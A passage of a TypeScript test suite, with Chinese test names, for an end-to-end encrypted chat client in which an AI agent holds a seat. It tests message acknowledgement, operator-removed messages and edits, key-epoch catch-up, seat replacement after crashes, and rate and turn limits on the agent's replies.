  await r.sync(() => Promise.resolve({ entries: [{ at: 7, r: o.sign("revoke", { ts: T0 }, me) }], now: 7, more: false }));
  assert.deepEqual([fps.every((fp) => r.has(fp)), r.has(me.fingerprint), new Revocations(root, relay).has(fps[0]!)], [true, true, true]);
  assert.deepEqual((JSON.parse(fs.readFileSync(file, "utf8")) as { cursors: unknown }).cursors, { other: 5, "https://relay.example": 7 });
});

test("還沒解開的很多則：已處理位置越過它們，最前面那幾則也記得住", () => {
  const core = new SeatCore({ seat: "C", card: { kind: "agent" }, mode: "mentions", maxTriggerAge: 600, maxRepliesPerMinute: 6, manualAck: true, deliversForMe: false, revoked: () => false }, { v: 1, lastSeenSeq: 0 }, T0);
  core.handle({ t: "welcome", members: ["A", "B", "C"], seq: 0, cursor: 0, after: 0 }, T0);
  core.handle({ t: "message", m: { seq: 1000, from: "B", ts: T0, text: "後面的", ai: false, notice: false, sigFP: "" } }, T0);
  core.acked(1000, Array.from({ length: 999 }, (_, i) => i + 1));
  assert.equal(core.state.lateUnackedSeqs?.[0], 1);
});

test("等了很久才解開的那一則：後面隔了再多則，照樣交出來", () => {
  const core = new SeatCore({ seat: "C", card: { kind: "agent" }, mode: "mentions", maxTriggerAge: 600, maxRepliesPerMinute: 6, manualAck: false, deliversForMe: false, revoked: () => false }, { v: 1, lastSeenSeq: 0 }, T0), say = (seq: number): number => core.handle({ t: "message", m: { seq, from: "B", ts: T0, text: "話", ai: false, notice: false, sigFP: "" } }, T0).length;
  core.handle({ t: "welcome", members: ["A", "B", "C"], seq: 0, cursor: 0, after: 0 }, T0);
  for (let i = 2; i < 9_300; i++) say(i), core.notePending([1]);
  assert.deepEqual([say(1), say(1)], [1, 0]);
});

test("少了哪幾則：看這台自己處理到哪，不看整席讀到哪", () => {
  const at = (after: number, cursor: number): string[] => {
    const core = new SeatCore({ seat: "C", card: { kind: "agent" }, mode: "mentions", maxTriggerAge: 600, maxRepliesPerMinute: 6, manualAck: true, deliversForMe: false, revoked: () => false }, { v: 1, lastSeenSeq: 3 }, T0);
    core.handle({ t: "welcome", members: ["A", "B", "C"], seq: 4_050, cursor, after }, T0);
    return core.handle({ t: "expired", before: 41, after }, T0).map((e) => (e.t === "warning" ? /seq (\d+–\d+)/.exec(e.message)![1]! : ""));
  };
  assert.deepEqual([at(3, 4_040), at(10, 3)], [["4–40"], ["11–40"]]);
});

test("伺服器清掉的是本來就不給他看的（開場之後、加入以前）：不說成少了", () => {
  // lost＝伺服器記的「清掉了這一席還沒讀的，到哪一則之前」
  for (const [name, acked, cursor, first, lost, want] of [["清掉了一段", 5, 5, 10, 10, [[10, 5]]], ["另一台讀過了、這一台沒收到", 5, 12, 10, 0, [[10, 5]]], ["上一次已讀沒有送到", 5, 3, 10, 10, [[10, 5]]], ["剛好接得上", 9, 9, 10, 0, []], ["沒清過", 5, 5, 1, 0, []],
    ["第一次進來（席位自己記得進來過沒有）", undefined, 0, 10, 10, [[10, undefined]]], ["清掉的都是他加入以前的", 5, 5, 10, 0, []], ["很久以前清過，這次清的不給他看", 20, 20, 30, 10, []]] as const) {
    const w = new Small(), k = w.in(), events: RoomEvent[] = [];
    if (acked !== undefined) k.noteAcked(acked);
    const c = new Connection({ keys: k, gate: new AckGate(), retryWait: 0, reads: () => true, fetchRecord: () => Promise.resolve(null), fetchEnd: () => Promise.resolve(null), onEnd: () => {}, emit: (e) => events.push(e) });
    c.attach({ open: true, send: () => {}, close: (why) => c.down(why) });
    c.receive(JSON.stringify({ t: "welcome", protocol: 4, member: "C", seq: 40, first, expiredBefore: lost, seats: {}, cursor, caps: [] }));
    assert.deepEqual(events.flatMap((e) => (e.t === "expired" ? [[e.before, e.after]] : [])), want, name);
  }
});

test("營運者移除了一則：照作者刪掉的處理，已經收到的不再交給模型；移除之後才打開的也不交", () => {
  const w = new Small(), l = line(w.in(w.B)), core = new SeatCore({ seat: "C", card: { kind: "agent" }, mode: "mentions", maxTriggerAge: 600, maxRepliesPerMinute: 6, manualAck: false, deliversForMe: false, revoked: () => false }, { v: 1, lastSeenSeq: 0 }, T0);
  l.msg(1, "system", { payload: '{"sys":"message-removed","target":7}' }), l.msg(2, "system", { payload: '{"sys":"message-removed","target":0}' }), l.msg(3, "system", { payload: '{"sys":"message-removed","target":"x"}' });
  assert.deepEqual(l.events.filter((e) => e.t === "messageRemoved"), [{ t: "messageRemoved", target: 7, seq: 1 }]);
  const say = (seq: number, text: string, more: Json = {}): unknown[] => core.handle({ t: "message", m: { seq, from: "B", ts: T0, text, ai: false, notice: false, sigFP: "b", ...more } }, T0), removed = (target: number, seq = target + 1): RoomEvent => ({ t: "messageRemoved", target, seq });
  core.handle({ t: "welcome", members: ["A", "B", "C"], seq: 0, cursor: 0, after: 0 }, T0);
  say(1, "@C 留著的"), say(2, "@C 移除的");
  const [told, ...rest] = core.handle(removed(2), T0);
  assert.ok(told?.t === "message" && rest.length === 0);
  const { seq, op, target, text, forMe, trigger, maybeForMe } = told.m;
  assert.deepEqual({ seq, op, target, text, forMe, trigger, maybeForMe }, { seq: 3, op: "delete", target: 2, text: "", forMe: false, trigger: false, maybeForMe: false }, "位置是那個通知自己的：借用別的號碼，之後那個位置的話會被當成來過了");
  assert.deepEqual(core.handle(removed(2), T0), [], "只說一次");
  say(5, "@C 改一改", { op: "edit", target: 2 });
  const f = core.frame({ ws: WS }, { target: 2 });
  assert.deepEqual([f.targetDeleted, /移除的|改一改/.test(f.user), f.user.includes("留著的")], [true, false, true]);
  assert.deepEqual([core.handle(removed(7), T0), say(7, "@C 晚到的"), core.log.some((m) => m.seq === 7)], [[], [], false]);
});

/** 席位的規則，不連線。hear＝說一則，回交出來的那一則是不是新的（undefined＝沒有交） */
function rules(state: Partial<SeatState>, manualAck = false) {
  const core = new SeatCore({ seat: "C", card: { kind: "agent" }, mode: "mentions", maxTriggerAge: 600, maxRepliesPerMinute: 6, manualAck, deliversForMe: false, revoked: () => false }, { v: 1, ...state }, T0);
  const ops = (evs: SeatEvent[]): string[] => evs.flatMap((e) => (e.t === "message" ? [`${e.m.seq} ${e.m.op ?? ""} ${e.m.target ?? 0} ${e.m.text}`] : []));
  const say = (seq: number, text: string, more: Json = {}): SeatEvent[] => core.handle({ t: "message", m: { seq, from: "B", ts: T0, text, ai: false, notice: false, sigFP: "b", ...more } }, T0);
  return {
    core, say, enter: (seq: number, cursor: number, after: number): void => void core.handle({ t: "welcome", members: ["A", "B", "C"], seq, cursor, after }, T0),
    hear: (seq: number): boolean | undefined => say(seq, "@C 話").flatMap((e) => (e.t === "message" ? [e.m.live] : []))[0],
    removed: (target: number, seq: number): string[] => ops(core.handle({ t: "messageRemoved", target, seq }, T0)),
    lost: (before: number, after = 10): string[] => core.handle({ t: "expired", before, after }, T0).map((e) => (e.t === "warning" ? /seq ([\d–、…]+)/.exec(e.message)![1]! : "")),
    shown: (target?: number): ReturnType<SeatCore["frame"]> => core.frame({ ws: WS }, { target }),
  };
}

test("這一席讓給另一台過：它處理過的那一段，接回來之後還沒走完就當掉，重開照樣不再回一次；還打不開的也一樣", () => {
  const a = rules({ lastSeenSeq: 10, replacedAt: 10 });
  a.enter(11, 11, 10);
  const b = rules(structuredClone(a.core.state)); // 當掉、重開
  b.enter(11, 11, 10);
  assert.deepEqual([b.hear(11), b.hear(12), b.core.state.replacedAt], [false, true, undefined]);
  const c = rules({ lastSeenSeq: 10, replacedAt: 10 });
  c.enter(12, 11, 10), c.hear(12), c.core.notePending([11]);
  const d = rules(structuredClone(c.core.state));
  d.enter(12, 12, 10);
  assert.equal(d.hear(11), false);
  const e = rules({ lastSeenSeq: 10 }, true);
  e.enter(10, 10, 10), e.hear(11), e.core.replaced(), e.core.acked(11, []), e.enter(13, 13, 11);
  assert.deepEqual([e.hear(12), e.hear(13), e.hear(14)], [false, false, true], "讓出去之後才確認的，不會把它處理的那一段弄丟");
});

test("讓出去的時候前面還有一則打不開、後面的先處理了：那一台處理過它，換回來不再叫一次；讓了兩次也一樣。它沒有讀到的照樣叫", () => {
  const hole = (k: ReturnType<typeof rules>): void => (k.core.notePending([11]), k.hear(12), k.core.notePending([11]));
  const a = rules({ lastSeenSeq: 10 });
  a.enter(10, 10, 10), hole(a), a.core.replaced();
  const b = rules(structuredClone(a.core.state));
  b.enter(12, 12, 10);
  const c = rules({ lastSeenSeq: 9 });
  c.enter(9, 9, 9), c.core.replaced(), c.enter(11, 11, 9), hole(c), c.core.replaced(), c.enter(12, 12, 9);
  const d = rules({ lastSeenSeq: 10 });
  d.enter(10, 10, 10), hole(d), d.core.replaced(), d.enter(12, 10, 10);
  assert.deepEqual([b.hear(11), c.hear(11), d.hear(11)], [false, false, true]);
  const e = rules({ lastSeenSeq: 12, lateUnackedSeqs: [11], replacedAt: 10 }); // 換回來、走完那一段之後才當掉
  e.enter(12, 12, 10), e.hear(13);
  const f = rules(structuredClone(e.core.state));
  f.enter(13, 13, 10);
  assert.deepEqual([e.core.state.replacedAt, f.hear(11)], [undefined, false]);
});

test("同一則再試：不再扣一次速率；換了內容、換了編號照扣。先看回合上限", () => {
  const fresh = (): SeatCore => new SeatCore({ seat: "C", card: { kind: "agent" }, mode: "mentions", maxTriggerAge: 600, maxRepliesPerMinute: 2, manualAck: false, deliversForMe: false, revoked: () => false }, { v: 1, lastSeenSeq: 0 }, T0);
  const gate = (k: SeatCore, key: string | undefined, content = "嗨"): string => k.gate({ ai: true, notice: false, parts: 1, key, content }, T0), one = fresh(), k = fresh();
  let room = 0; // 一下子送得出幾則
  while (gate(one, undefined) === "ok") room++;
  assert.deepEqual(Array.from({ length: 8 }, () => gate(k, "a")), Array(8).fill("ok"), "斷線的時候試了八次、一次都沒送到");
  let more = 0;
  while (gate(k, `b${more}`) === "ok") more++;
  assert.deepEqual([room < 8, more, gate(k, "a", "換了內容")], [true, room - 1, "rate_limited"]);
  k.handle({ t: "policy", policy: { ...k.status(), aiTurnBudget: 1 } as never, seq: 1 }, T0);
  k.own({ seq: 5, text: "我說的", ai: true, mentions: [], notice: false }, T0);
  assert.equal(gate(k, "a"), "ai_turn_budget");
});

test("等席位資料等到被伺服器清掉：後面的處理過了也要說一聲；外掛還沒確認過也一樣。隔了幾千則才解開的照樣交", () => {
  const a = rules({ lastSeenSeq: 12, lateUnackedSeqs: [11] });
  a.enter(12, 10, 10);
  assert.deepEqual([a.lost(12), a.core.state.lateUnackedSeqs], [["11"], undefined]);
  const holes = rules({ lastSeenSeq: 13, lateUnackedSeqs: [11, 13] });
  holes.enter(13, 10, 10);
  assert.deepEqual(holes.lost(17), ["11、13–16"], "只說真的沒處理的，中間處理過的不算");
  const between = rules({ lastSeenSeq: 10 });
  between.enter(10, 10, 10), between.core.notePending([11]);
  for (const seq of [12, 15]) between.core.own({ seq, text: "我說的", ai: true, mentions: [], notice: false }, T0);
  assert.deepEqual(between.lost(16), ["11、13–14"], "中間夾著自己說的，也不算");
  const b = rules({ lastSeenSeq: 10 }, true);
  b.enter(10, 10, 10), b.core.notePending([11]), b.hear(12), b.core.notePending([11]);
  assert.deepEqual(b.lost(12), ["11"]);
  const c = rules({ lastSeenSeq: 0 }, true);
  c.enter(0, 0, 0);
  for (let i = 2; i < 9_300; i++) c.hear(i), c.core.notePending([1]);
  assert.deepEqual([c.hear(1), c.hear(1), c.hear(5)], [true, undefined, undefined]);
  const fresh = rules({});
  fresh.enter(40, 0, 0);
  assert.deepEqual(fresh.lost(41, 0), [], "第一次進來：清掉的是加入以前的");
  const mine = rules({ lastSeenSeq: 9 }, true), own = (seq: number): unknown => mine.core.own({ seq, text: "我說的", ai: true, mentions: [], notice: false }, T0);
  mine.enter(9, 9, 9), own(10), own(12);
  assert.deepEqual([mine.lost(11, 9), mine.lost(13, 9), rules(structuredClone(mine.core.state)).lost(11, 9)], [[], ["11"], []], "清掉的是自己說的：不算沒看到，重開之後也記得");
});

test("營運者移除：離線時移除的、只移除一則編輯、原文已經不在手上、自己說的", () => {
  const a = rules({ lastSeenSeq: 0 });
  a.enter(0, 0, 0), a.say(1, "@C 留著的"), a.say(2, "@C 移除的");
  assert.deepEqual([a.removed(2, 2), a.removed(2, 5), a.shown(2).targetDeleted, a.shown().user.includes("移除的")], [[], ["5 delete 2 "], true, false], "先補到原本位置上的佔位，正式的通知照樣算");
  const b = rules({ lastSeenSeq: 0 });
  b.enter(0, 0, 0), b.say(1, "@C 原本的"), b.say(2, "@C 改一次", { op: "edit", target: 1 }), b.say(3, "@C 壞話", { op: "edit", target: 1 });
  assert.deepEqual([b.removed(3, 4), /改一次/.test(b.shown().user), /壞話/.test(b.shown().user)], [["4 edit 1 @C 改一次"], true, false]);
  assert.deepEqual([b.removed(2, 5), /原本的/.test(b.shown().user), /改一次|壞話/.test(b.shown().user)], [["5 edit 1 @C 原本的"], true, false]);
  const c = rules({ lastSeenSeq: 0 });
  c.enter(0, 0, 0), c.say(1, "@C 原本的"), c.say(2, "@C 壞話", { op: "edit", target: 1 });
  for (let i = 3; i <= 301; i++) c.say(i, "話"); // 紀錄只有最近 300 則
  assert.deepEqual([c.removed(2, 302), c.removed(1, 303), c.shown(1).targetDeleted], [["302 delete 1 "], [], true], "原文已經不在手上：當成刪掉；早就不在紀錄裡的，問得到它被移除了");
  const d = rules({ lastSeenSeq: 0 });
  d.enter(0, 0, 0), d.removed(1, 2), d.core.own({ seq: 1, text: "我說過、被移除的", ai: true, mentions: [], notice: false }, T0);
  assert.equal(d.core.log.some((m) => m.seq === 1), false, "重送的回音晚到，也不會放回來");
  for (const byOperator of [true, false]) { // 原文已經收回了，再移除它的編輯
    const e = rules({ lastSeenSeq: 0 });
    e.enter(0, 0, 0), e.say(1, "@C 原本的"), e.say(2, "@C 改一次", { op: "edit", target: 1 });
    if (byOperator) e.removed(1, 3);
    else e.say(3, "", { op: "delete", target: 1 });
    assert.deepEqual([e.removed(2, 4), e.shown(1).targetDeleted, /原本的|改一次/.test(e.shown().user)], [[], true, false], byOperator ? "營運者先移除了原文" : "作者先刪了");
  }
  const f = rules({ lastSeenSeq: 0 });
  f.enter(0, 0, 0), f.say(1, "@C 原本的"), f.say(2, "@C 壞話", { op: "edit", target: 1 }), f.say(3, "@C 改好了", { op: "edit", target: 1 });
  for (let i = 4; i <= 301; i++) f.say(i, "話");
  assert.deepEqual(f.removed(2, 302), ["302 edit 1 @C 改好了"], "原文不在手上，移除的是比較舊的那一次編輯：照後來那一版，不是刪掉");
  // 排著的門：移除的是中間那一次編輯，現在這一版沒變，記得自己是照第幾則；再移除現在這一版，退到還在的那一版
  const h = rules({ lastSeenSeq: 0 }), out = (evs: SeatEvent[]): SeatMessage[] => evs.flatMap((e) => (e.t === "message" ? [e.m] : []));
  h.enter(0, 0, 0);
  let queue = out(h.say(1, "@C 原本的"));
  const seen = (evs: SeatEvent[]): [string, number | undefined] => { for (const op of out(evs)) queue = changed(queue, op); return [queue[0]!.text, queue[0]!.edited]; };
  for (let i = 2; i <= 301; i++) h.say(i, "話");
  const gone = (target: number, seq: number): SeatEvent[] => h.core.handle({ t: "messageRemoved", target, seq }, T0);
  assert.deepEqual([seen(h.say(312, "@C 改一次", { op: "edit", target: 1 })), seen(h.say(313, "@C 改兩次", { op: "edit", target: 1 })), seen(gone(312, 315)), seen(gone(313, 316))],
    [["@C 改一次", 312], ["@C 改兩次", 313], ["@C 改兩次", 313], ["@C 原本的", undefined]]);
  // 房裡聊了很多，那一則早就不在紀錄裡：作者先刪、後刪都認得；別的身分刪的不算
  for (const [at, sigFP, gone] of [[2, "b", true], [310, "b", true], [310, "x", false]] as const) {
    const g = rules({ lastSeenSeq: 0 });
    g.enter(0, 0, 0), g.say(1, "@C 問題");
    for (let i = 2; i <= 312; i++) i === at ? g.say(i, "", { op: "delete", target: 1, sigFP }) : g.say(i, "話");
    assert.deepEqual([g.core.log.some((m) => m.seq === 1), g.shown(1).targetDeleted], [false, gone], `第 ${at} 則刪的，身分 ${sigFP}`);
  }
});

test("後面那一份信封裡才有以前的鑰匙：補到中途的那一代沒有，不能就放棄", () => {
  const w = new Small(), k = w.keys, one = w.say(w.B, { text: "第 1 代說的" }), t2 = turn(WS, 2, w.t1.id, w.rows, T0 + 1, w.A.identity), t3 = turn(WS, 3, t2.id, w.rows, T0 + 2, w.A.identity);
  k.joined(w.A.fp, undefined), setOwn(k, w.C.now.own, T0), k.learn(record(w.B.now.own.wire));
  const l = line(k, undefined, undefined, { epoch: 3 });
  l.give({ t: "commit", seq: 0, c: w.t1.wire }), l.msg(1, "B", one), l.give({ t: "commit", seq: 1, c: t2.wire, x: w.box(t2, [t2]) });
  const half = l.events.some((e) => e.t === "error");
  l.give({ t: "commit", seq: 1, c: t3.wire, x: w.box(t3, [w.t1, t2, t3]) }, { t: "live" });
  assert.deepEqual([half, l.texts], [false, ["第 1 代說的"]]);
});

test("一直沒有被放行的人：伺服器清掉的本來就看不到，不說成少了；放行之後，他看得到的真的清掉了才說", () => {
  for (const [first, want] of [[5, []], [8, [8]]] as const) {
    const w = new Small(), k = w.keys, t1 = turn(WS, 1, "", w.rows.filter((r) => r.s !== "C"), T0, w.A.identity), t2 = turn(WS, 2, t1.id, w.rows.map((r) => (r.s === "C" ? { ...r, since: 2 } : r)), T0 + 1, w.A.identity);
    k.joined(w.A.fp, undefined), setOwn(k, w.C.now.own, T0);
    const l = line(k, undefined, undefined, { epoch: 2, seq: 9, first, expiredBefore: first }), lost = (): number[] => l.events.flatMap((e) => (e.t === "expired" ? [e.before] : [])), early = lost();
    l.give({ t: "commit", seq: 6, c: t2.wire, x: w.box(t2, [t2]) }, { t: "live" });
    assert.deepEqual([early, lost()], [[], want]);
  }
});

test("離線一陣子、又換過一代才回來：真的清掉的那一段要說，不能等名單到齊才算（那時候已經補到後面了）", () => {
  const w = new Small(), k = w.in(w.A, w.B), t2 = turn(WS, 2, w.t1.id, w.rows, T0 + 1, w.A.identity);
  k.noteAcked(10);
  const l = line(k, undefined, undefined, { epoch: 2, seq: 101, first: 101, cursor: 10, expiredBefore: 101 });
  l.msg(101, "B", w.say(w.B, { text: "還在的" })), l.give({ t: "commit", seq: 101, c: t2.wire, x: w.box(t2, [w.t1, t2]) }, { t: "live" });
  assert.deepEqual([l.events.filter((e) => e.t === "expired" || e.t === "message").map((e) => e.t), l.events.find((e) => e.t === "expired")], [["expired", "message"], { t: "expired", before: 101, after: 10 }]);
});

test("名單落後著回來，之前有一則沒送到：放行、補完之後認得它沒有送到，下一則不接在它後面", () => {
  const w = new Small(), k = w.in(w.A), text = (s: string): Buffer => Buffer.from(JSON.stringify({ text: s })), one = k.seal(text("送到的"), T0 + 5);
  k.accepted(one, 1);
  k.seal(text("沒送到的"), T0 + 6);
  const t2 = turn(WS, 2, w.t1.id, w.rows.filter((r) => r.s !== "C"), T0 + 1, w.A.identity), t3 = turn(WS, 3, t2.id, w.rows.map((r) => (r.s === "C" ? { ...r, since: 3 } : r)), T0 + 2, w.A.identity);
  const l = line(k, undefined, undefined, { epoch: 2, seq: 1 });
  l.give({ t: "live" }, { t: "commit", seq: 1, c: t3.wire, x: w.box(t3, [t3]) }, { t: "live" });
  assert.equal(w.prevOf(k.seal(text("之後的"), T0 + 7).payload, t3), one.mid);
});

test("重新放行，從頭補到一半：補完之前不能說話；中途那一份名單上沒有這一台，不算被換掉", () => {
  const w = new Small(), k = w.in(w.A), other = new Person(WS, "C", T0), t2 = turn(WS, 2, w.t1.id, w.rows.map((r) => (r.s === "C" ? { ...r, id: other.fp, since: 2 } : r)), T0 + 1, w.A.identity), t3 = turn(WS, 3, t2.id, w.rows, T0 + 2, w.A.identity);
  const l = line(k, undefined, undefined, { epoch: 2 }), can = (): boolean => l.events.some((e) => e.t === "sendable" && e.on);
  l.give({ t: "live" }); // 還沒放行：什麼都沒有補
  l.give({ t: "commit", seq: 0, c: t2.wire });
  const half = [k.waitingFor(w.C.fp), l.c.caughtUp];
  l.give({ t: "commit", seq: 0, c: t3.wire, x: w.box(t3, [w.t1, t2, t3]) });
  const early = can();
  l.give({ t: "live" });
  assert.deepEqual([half, early, can()], [["replaced", false], false, true]);
});

test("自己的名片、編輯另外記：一直編輯也不會把真的說過的擠掉，別人回覆它照樣叫得到", () => {
  const { core } = rules({ lastSeenSeq: 0 });
  core.own({ seq: 1, text: "我說的", ai: true, mentions: [], notice: false }, T0);
  for (let i = 2; i < 3_000; i++) core.noteOwnControl(i);
  assert.deepEqual([core.state.ownSeqs, core.state.ownControls?.length], [[1], 200]);
});

test("伺服器那邊已經是更新的一代、卻沒有給這一台：手上那一份不能拿來說話，說得出在等主持人；補到了就照常", () => {
  const w = new Small(), k = w.in(w.A), t2 = turn(WS, 2, w.t1.id, w.rows.filter((r) => r.s !== "C"), T0 + 1, w.A.identity), t3 = turn(WS, 3, t2.id, w.rows, T0 + 2, w.A.identity);
  const l = line(k, undefined, undefined, { epoch: 2 }), on = (): RoomEvent[] => l.events.filter((e) => e.t === "sendable");
  l.give({ t: "live" });
  assert.deepEqual([on(), k.canSend, k.waitingFor(w.C.fp)], [[], false, "waitingForHost"]);
  l.give({ t: "commit", seq: 0, c: t2.wire }, { t: "commit", seq: 0, c: t3.wire, x: w.box(t3, [t3]) }, { t: "live" });
  assert.deepEqual([on(), k.epoch], [[{ t: "sendable", on: true }], 3]);
});

test("同一席在別台說過的那一則先交出去了，前面還扣著的才解開：確認自己那一則，不能把它一起放掉", () => {
  const w = new Small(), k = w.in(w.A), late = w.say(w.B, { text: "晚到的" }), own = w.say(w.C, { text: "我在別台說的" }), l = line(k, () => new Promise(() => {}), undefined, {}, new AckGate({ exactLate: true })), acks = (): unknown[] => l.sent.filter((f) => f.t === "ack").map((f) => f.seq);
  k.learn(record(w.C.now.own.wire));
  l.msg(1, "B", late), l.msg(2, "C", own);
  k.learn(record(w.B.now.own.wire));
  l.c.keysChanged();
  l.c.ack(2, [2]);
  assert.deepEqual([l.texts, acks()], [["我在別台說的", "晚到的"], []]);
  l.c.ack(2, [1]);
  assert.deepEqual(acks(), [2]);
});

test("開場之後、加入以前的，伺服器清掉了：另一台讀得比較前面，也不說成少了", () => {
  const w = new Small(), k = w.keys, solo = turn(WS, 1, "", w.rows.slice(0, 1), T0, w.A.identity), t2 = turn(WS, 2, solo.id, w.rows.filter((r) => r.s !== "C").map((r) => (r.s === "A" ? r : { ...r, since: 2 })), T0 + 1, w.A.identity);
  const t3 = turn(WS, 3, t2.id, w.rows.map((r) => (r.s === "A" ? r : r.s === "C" ? { ...r, since: 3, open: 1 } : { ...r, since: 2 })), T0 + 2, w.A.identity), hello = w.say(w.A, { text: "開場" }, solo);
  k.joined(w.A.fp, undefined), setOwn(k, w.C.now.own, T0), k.learn(record(w.A.now.own.wire));
  const l = line(k, undefined, undefined, { epoch: 3 });
  l.give({ t: "commit", seq: 0, c: solo.wire }), l.msg(1, "A", hello), l.give({ t: "commit", seq: 4, c: t3.wire, x: w.box(t3, [t3, solo]) }, { t: "live" });
  l.c.ack(1);
  const lost = (first: number): RoomEvent[] => line(k, undefined, undefined, { epoch: 3, seq: 9, first, cursor: 8 }).events.filter((e) => e.t === "expired");
  assert.deepEqual([l.texts, k.acked, lost(5), lost(7)], [["開場"], 1, [], [{ t: "expired", before: 7, after: 4 }]]);
});

test("同一席的另一台讀過了，這台還沒處理的那一則照樣算新的：伺服器從這台自己的位置接著給", () => {
  const core = new SeatCore({ seat: "C", card: { kind: "agent" }, mode: "mentions", maxTriggerAge: 600, maxRepliesPerMinute: 6, manualAck: true, deliversForMe: false, revoked: () => false }, { v: 1, lastSeenSeq: 2, lateUnackedSeqs: [1] }, T0);
  core.handle({ t: "welcome", members: ["A", "B", "C"], seq: 2, cursor: 2, after: 0 }, T0);
  const [e] = core.handle({ t: "message", m: { seq: 1, from: "B", ts: T0, text: "@C 在嗎", ai: false, notice: false, sigFP: "" } }, T0);
  assert.ok(e?.t === "message" && e.m.trigger);
  core.handle({ t: "welcome", members: ["A", "B", "C"], seq: 2, cursor: 2, after: 2 }, T0);
  assert.equal(core.state.lateUnackedSeqs, undefined, "伺服器不會再給的，不用再記");
});

test("主持人放行了誰：還沒說過話也算房裡的一位真人", () => {
  const core = new SeatCore({ seat: "C", card: { kind: "agent" }, mode: "auto", maxTriggerAge: 600, maxRepliesPerMinute: 6, manualAck: false, deliversForMe: false, revoked: () => false }, { v: 1, lastSeenSeq: 0 }, T0);
  core.handle({ t: "welcome", members: ["A", "C"], seq: 0, cursor: 0, after: 0 }, T0);
  core.handle({ t: "list", epoch: 2, members: ["A", "B", "C"].map((s) => ({ s, id: "", since: 1, host: s === "A" })), newcomers: ["B"] }, T0);
  core.handle({ t: "roster", members: ["A", "B", "C"] }, T0);
  assert.deepEqual(core.state.humanSeats, ["B"]);
});

// ── 整席 ──

class Seat {
  readonly events: SeatEvent[] = [];
  readonly logs: string[] = [];
  seat!: AgentSeat;
  static async open(t: TestContext, r: FakeRoom, url: string, root: string, more: Partial<SeatConfig> = {}): Promise<Seat> {
    const s = new Seat();
    s.seat = await AgentSeat.open({
      ws: WS, seat: "C", token: "tok-C", relay: new URL(url), card: { kind: "agent", vendor: "codex" }, name: "小明", ownerSeat: "A", expectHostFP: r.host.fp, mode: "mentions", maxRepliesPerMinute: 0, maxTriggerAge: 600,
      root, stateDir: path.join(root, "seat"), ack: "auto", deliversForMe: false, readyTimeout: 10_000, version: "0", log: (l) => s.logs.push(l), ...more,
    }, (e) => s.events.push(e));
    t.after(() => s.seat.stop());
    s.seat.start();
    return s;
  }
}
async function room(t: TestContext): Promise<{ r: FakeRoom; url: string; root: string }> {
  const r = new FakeRoom();
  t.after(() => r.stop());
  return { r, url: await r.start(), root: tmp() };
}

test("收到就算讀過的席位，前面還卡著一則：後面那一則重開之後不會再當成新的", async (t) => {
  const { r, url, root } = await room(t), s = await Seat.open(t, r, url, root), b = r.person("B"), d = r.person("D"), got = (x: Seat): [string, boolean][] => x.events.flatMap((e) => (e.t === "message" ? [[e.m.text, e.m.live] as [string, boolean]] : []));
  await r.until(() => s.seat.core.e2eActive && s.seat.keys.members.length === 4);
  r.answers = Array.from({ length: 40 }, () => ({ path: new RegExp(d.now.id), status: 503, body: { error: "workspace_unavailable" } })); // D 的席位資料一直拿不到
  r.say("D", { text: "@C 一" });
  r.say("B", { text: "@C 二" });
  await r.until(() => got(s).length === 1);
  await wait(50);
  s.seat.stop();
  r.answers = [];
  const again = await Seat.open(t, r, url, root);
  await r.until(() => got(again).some(([text]) => text === "@C 一"));
  assert.deepEqual([got(s), got(again).filter(([, live]) => live)], [[["@C 二", true]], [["@C 一", true]]]);
  assert.ok(b);
});

test("這一席被別把身分佔過（還沒放行）：伺服器一則都不補、照樣說補完了。換回來、真的補過才說話，接在真的送到的那一則後面", async (t) => {
  const { r, url, root } = await room(t), s = await Seat.open(t, r, url, root);
  await r.until(() => s.seat.core.e2eActive);
  r.person("B");
  await wait(300); // 為了新來的人再報一次名字：等它報完
  r.mute = true; // 送到了，回音沒有來
  const lost = s.seat.send({ text: "一" });
  await r.until(() => r.read().some((m) => m.text === "一"));
  s.seat.stop();
  await lost;
  [r.mute, r.approves] = [false, false];
  r.publish(o.makeRecord(WS, "C", new s1.KemKey().publicKey, new s1.MessageKey().publicKey, Date.now() + 1000, undefined, new s1.IdentityKey()));
  const back = await Seat.open(t, r, url, root);
  assert.ok((await back.seat.send({ text: "二" })).ok);
  const said = r.read().filter((m) => m.from === "C"), prev = (n: number): string => { const e = r.log.find((x) => "payload" in x && x.seq === said[n]!.seq) as { payload: string }, t1 = r.turns.find((x) => x.epoch === o.readEnvelope(e.payload)!.epoch)!; return o.openMessage(o.readEnvelope(e.payload)!.box, placeOf(WS, t1, "C"))!.prev; };
  const two = said.findIndex((m) => m.text === "二");
  assert.equal(prev(two), said[two - 1]!.mid);
});

test("席位資料連著被換掉兩次，第一次換回來的回音晚到：第二次照樣幾秒內換回來", async (t) => {
  const { r, url, root } = await room(t), s = await Seat.open(t, r, url, root);
  await r.until(() => s.seat.core.e2eActive);
  const me = new s1.IdentityKey(fs.readFileSync(path.join(root, "seat", "identity.v4"))), other = (at: number): o.SeatRecord => r.publish(o.makeRecord(WS, "C", new s1.KemKey().publicKey, new s1.MessageKey().publicKey, Date.now() + at, undefined, me)), was = r.posts.length;
  let answer = (): void => {};
  r.slowSeat = new Promise<void>((done) => { answer = done; });
  other(1_000);
  await r.until(() => r.posts.length === was + 1); // 收下了，回音還在路上
  r.slowSeat = undefined;
  other(5_000);
  await wait(1_700);
  answer();
  await r.until(() => r.posts.length === was + 2, 9_000);
});

test("伺服器收下了席位資料、這台卻寫不進檔案：說得出來，過一下再試，不是等一小時", { skip: process.platform === "win32" }, async (t) => {
  const { r, url, root } = await room(t);
  let answer = (): void => {};
  r.slowSeat = new Promise<void>((done) => { answer = done; });
  const s = await Seat.open(t, r, url, root);
  await r.until(() => r.posts.length === 1);
  const free = block(path.join(root, "roomkeys", `${WS}.C.room`));
  r.slowSeat = undefined;
  answer();
  await r.until(() => s.events.some((e) => e.t === "error" && e.code === "key_file_unwritable"), 3_000);
  free();
  await r.until(() => s.seat.core.e2eActive, 5_000);
});

test("伺服器說這台的席位資料比較舊、這台又記不下來：不能當成公布好了，寫得進去就換回來", { skip: process.platform === "win32" }, async (t) => {
  const { r, url, root } = await room(t), first = await Seat.open(t, r, url, root);
  await r.until(() => first.seat.core.e2eActive);
  const theirs = r.publish(o.makeRecord(WS, "C", new s1.KemKey().publicKey, new s1.MessageKey().publicKey, Date.now() + 5_000, undefined, new s1.IdentityKey(fs.readFileSync(path.join(root, "seat", "identity.v4")))));
  first.seat.stop();
